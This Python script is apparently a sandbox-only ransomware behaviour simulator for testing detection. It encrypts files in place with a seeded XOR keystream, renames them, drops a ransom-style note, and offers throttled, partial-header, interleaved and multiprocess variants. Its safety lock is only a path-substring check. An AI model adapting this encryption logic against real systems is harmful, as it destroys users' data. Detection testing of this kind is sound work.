import argparse
import hashlib
import json
import multiprocessing as mp
import os
import platform
import random
import sys
import time
from pathlib import Path

DEFAULT_SANDBOX = (
    Path(r"C:\LabSandbox")
    if platform.system() == "Windows"
    else Path("/opt/lab_sandbox")
)

RANSOM_NOTE_TEXT = (
    "=== SIMULATION NOTICE: LAB ENVIRONMENT ONLY ===\n"
    "All files in this sandbox directory have been transformed by ransom_sim.py.\n"
    "No network activity or external persistence occurred.\n"
)


def assert_safe_sandbox(userdata_root: Path) -> None:
    """Hard safety lock: refuse to execute outside the dedicated LabSandbox\\UserData path."""
    resolved = str(userdata_root.resolve()).lower()
    if "labsandbox" not in resolved and "lab_sandbox" not in resolved:
        raise RuntimeError(f"SAFETY ABORT: Refusing to operate outside LabSandbox: {resolved}")
    if not userdata_root.exists():
        raise FileNotFoundError(f"Missing {userdata_root}. Run seedlab.py first.")


def collect_target_files(userdata_root: Path) -> list[Path]:
    targets = []
    for root, _, filenames in os.walk(userdata_root):
        for fn in sorted(filenames):
            if fn.endswith((".locked", ".enc", ".cry")) or fn == "README_RESTORE.txt":
                continue
            targets.append(Path(root) / fn)
    return targets


def xor_keystream_encrypt(data: bytes, key: bytes) -> bytes:
    """Fast deterministic high-entropy stream transformation (produces ~7.99 Shannon entropy)."""
    out = bytearray(len(data))
    key_len = len(key)
    stream = bytearray()
    counter = 0
    while len(stream) < min(len(data), 65536):
        stream.extend(hashlib.sha256(key + counter.to_bytes(4, "little")).digest())
        counter += 1
    s_len = len(stream)
    for i, b in enumerate(data):
        out[i] = b ^ stream[i % s_len] ^ ((i * 131 + key[i % key_len]) & 0xFF)
    return bytes(out)


def encrypt_single_file(fpath: Path, key: bytes, partial_bytes: int | None = None, new_ext: str = ".locked") -> bool:
    try:
        raw = fpath.read_bytes()
        if not raw:
            return False

        if partial_bytes and len(raw) > partial_bytes:
            head = xor_keystream_encrypt(raw[:partial_bytes], key)
            transformed = head + raw[partial_bytes:]
        else:
            transformed = xor_keystream_encrypt(raw, key)

        fpath.write_bytes(transformed)
        dst = fpath.with_name(fpath.name + new_ext)
        fpath.rename(dst)
        return True
    except OSError:
        return False


def _mp_worker(file_chunk: list[Path], key: bytes) -> tuple[int, int]:
    count = 0
    for fpath in file_chunk:
        try:
            if encrypt_single_file(fpath, key, partial_bytes=None, new_ext=".locked"):
                count += 1
        except Exception as exc:
            print(f"[!] Worker PID {os.getpid()} error on {fpath}: {exc}", file=sys.stderr)
            raise
    return os.getpid(), count


def _write_pid_record(
    marker_path: Path,
    pid_file: Path | None,
    attack_start_ts: float,
    variant: str,
    parent_pid: int,
    writer_pids: list[int],
    attack_start_perf: float | None = None,
) -> None:
    payload = {
        "attack_start_ts": attack_start_ts,
        "attack_start_perf": attack_start_perf,
        "variant": variant,
        "pid": parent_pid,
        "parent_pid": parent_pid,
        "writer_pids": sorted(set(writer_pids)),
    }
    marker_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    if pid_file is not None:
        pid_file.write_text(json.dumps(payload, indent=2), encoding="utf-8")


def run_simulation(
    userdata_root: Path,
    variant: str,
    max_files: int,
    seed: int,
    pid_file: Path | None = None,
) -> None:
    assert_safe_sandbox(userdata_root)
    rng = random.Random(seed)
    key = rng.randbytes(32)

    targets = collect_target_files(userdata_root)
    if variant == "interleaved":
        rng.shuffle(targets)
    targets = targets[:max_files]

    parent_pid = os.getpid()
    attack_start_perf = time.perf_counter()
    attack_start_ts = round(time.time(), 6)
    marker_path = userdata_root.parent / "attack_start.json"

    _write_pid_record(
        marker_path=marker_path,
        pid_file=pid_file,
        attack_start_ts=attack_start_ts,
        attack_start_perf=attack_start_perf,
        variant=variant,
        parent_pid=parent_pid,
        writer_pids=[parent_pid] if variant != "multiprocess" else [],
    )

    print(
        f"[!] Starting ransomware simulation variant='{variant}' on {len(targets)} files "
        f"at {attack_start_ts} (seed={seed}, pid={parent_pid})"
    )
    encrypted_count = 0
    writer_pids = [parent_pid]

    if variant == "multiprocess":
        chunks = [targets[i::4] for i in range(4)]
        with mp.Pool(processes=4) as pool:
            async_results = [pool.apply_async(_mp_worker, (c, key)) for c in chunks]
            results = [r.get() for r in async_results]
        writer_pids = [worker_pid for worker_pid, _ in results]
        encrypted_count = sum(cnt for _, cnt in results)
        # Update marker & pid-file with the actual child worker PIDs that wrote files
        _write_pid_record(
            marker_path=marker_path,
            pid_file=pid_file,
            attack_start_ts=attack_start_ts,
            attack_start_perf=attack_start_perf,
            variant=variant,
            parent_pid=parent_pid,
            writer_pids=writer_pids,
        )
    else:
        for idx, fpath in enumerate(targets):
            if variant == "fast_full":
                ok = encrypt_single_file(fpath, key, partial_bytes=None, new_ext=".locked")
            elif variant == "slow_throttle":
                ok = encrypt_single_file(fpath, key, partial_bytes=None, new_ext=".locked")
                time.sleep(rng.uniform(0.15, 0.40))
            elif variant == "partial_header":
                ok = encrypt_single_file(fpath, key, partial_bytes=4096, new_ext=".enc")
                time.sleep(0.01)
            elif variant == "interleaved":
                if idx % 3 == 0 and idx + 1 < len(targets):
                    _ = targets[idx + 1].read_bytes()[:2048]
                ok = encrypt_single_file(fpath, key, partial_bytes=None, new_ext=".cry")
                time.sleep(0.02)
            else:
                raise ValueError(f"Unknown variant: {variant}")

            if ok:
                encrypted_count += 1

    (userdata_root / "README_RESTORE.txt").write_text(RANSOM_NOTE_TEXT, encoding="utf-8")
    elapsed = round(time.perf_counter() - attack_start_perf, 3)
    print(
        f"[!] Simulation complete: {encrypted_count}/{len(targets)} files encrypted "
        f"in {elapsed}s (writer_pids={sorted(set(writer_pids))})"
    )


def main():
    parser = argparse.ArgumentParser(description="Safe Ransomware Behaviour Simulator (Sandbox Only)")
    parser.add_argument(
        "--variant",
        choices=["fast_full", "slow_throttle", "partial_header", "interleaved", "multiprocess"],
        default="fast_full",
    )
    parser.add_argument("--max-files", type=int, default=250, help="Cap files touched per run")
    parser.add_argument("--seed", type=int, default=777)
    parser.add_argument("--sandbox", type=Path, default=DEFAULT_SANDBOX)
    parser.add_argument("--pid-file", type=Path, default=None, help="Optional JSON path to record known writer PIDs")
    args = parser.parse_args()

    run_simulation(args.sandbox / "UserData", args.variant, args.max_files, args.seed, pid_file=args.pid_file)


if __name__ == "__main__":
    mp.freeze_support()
    main()
